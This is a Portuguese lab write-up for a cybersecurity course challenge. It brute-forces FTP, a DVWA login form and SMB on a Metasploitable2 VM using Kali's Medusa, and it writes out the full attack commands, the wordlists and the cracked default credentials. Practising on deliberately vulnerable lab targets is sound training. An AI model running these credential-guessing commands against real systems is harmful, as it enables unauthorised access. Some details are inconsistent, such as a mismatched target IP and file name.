Simulando um Ataque de Brute Force 
Desafio Santander Cybersegurança 2025

Nesse desafio simularemos um atack de brute force , utilizando World listas criadas e utilizadas no Kali juntamente da ferramenta Medusa 

AMBIENTE
Meu ambiente de Virtualização e o Virtual Box, utilizaremos a versão do kali  2025/03 e Metasplitable2  configurado como Local-host  - Metasploitable2  192.168.56.105  e o Kali com 192.168.56.104

ATAQUE A SERVIÇO FTP
medusa -h 192.168.56.105 -U users.txt -P pass.txt -M ftp -t 6

CRIAÇÃO DOS ARQUIVOS
Feito a criação do arquivo de usuários e senhas (Wordlists) para o teste, foi utilizado os comandos abaixo.

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

Excutando o ataque com o comando abaixo:
medusa -h 192.168.56.105 -U users.txt -P pass.txt -M ftp -t 6 Onde o parametro -h especifica o host destino, o -U informa o arquivo com a lista de usuários, o - P informa o arquivo com a lista senhas, -M informa o módulo a ser utilizado, no caso o FTP, e o -t para abrir ne exemplo 6 conexões simultâneas.

A saída confirma uma combinação de usuário e senha como Usuário msfadmin e senha msfadmin.

Efetuando o acesso para ver se a combinação realmente está funcionando.
Acesso concedido.

ATAQUE A PÁGINA WEB COM WORDLISTS
Nesse caso iremos criar os arquivos com os usuário e as senhas conforme feito para o teste de ataque ao serviço de FTP, usamos os mesmos comandos.

echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

Após gerar os arquivos, iremos ao ataque de fato.

Iremos usar o comandos abaixo para ralizar as tentativas de acesso ao site em questão.

medusa -h 192.168.56.105 -U users.txt -P pass.txt -M http
-m PAGE:'dvwa/login.php'
-m FORM:'username=^USER^&password=^PASS^&Login=login'
-m 'FAIL=Login failed' -t 6

Após a execução do comando, pudemos ver entre as senhas testadas que o usuário admin e a senha password foi válida para acesso ao site.

ATAQUE SERVIÇO SMB
Vamos começar rodando o comando enum4linux -a 192.168.56.105 | tee enum4_output.txt

Com o comando obtivemos várias informações sobre o host em questão.

Vamos criar os aquivos de usuário e senha para realizar o ataque, com os comandos abaixo: echo -e "user\nmsfadmin\nservice" > smb_users.txt echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

Utilizaremos os comandos abaixo para efetuar o atack

medusa -h 192.168.56.105 -U smb_users.txt -P senhas_spray -M smbnt -t2 -T 50 onde: -h host albo -U indica qual arquivo ele vai buscar os usuários -P indica qual arquivo ele vai buscar as senhas -M indica o módulo que vai ser usado, no caso o módulo smbnt -t número de tentativas simultâneas, no caso 2

T hosts em paralelo
Executando o comando temos a saída. Analisando a saída do comando percebemos que temos uma saida AACOUNT FOUND com o usuário msfadmin e senha msfadmin, na qual será usada para acesso ao compartilhamento de rede.

Agora iremos testar o acesso ao compartilhamento no host destino com o comando abaixo:

smbclient -L //192.168.222.3 -U msfadmin e posteriormente colocando a senha msfadmin.

desta maneira finalizamos o Desafio de Atack de brut force utilizando Kali + Medusa 



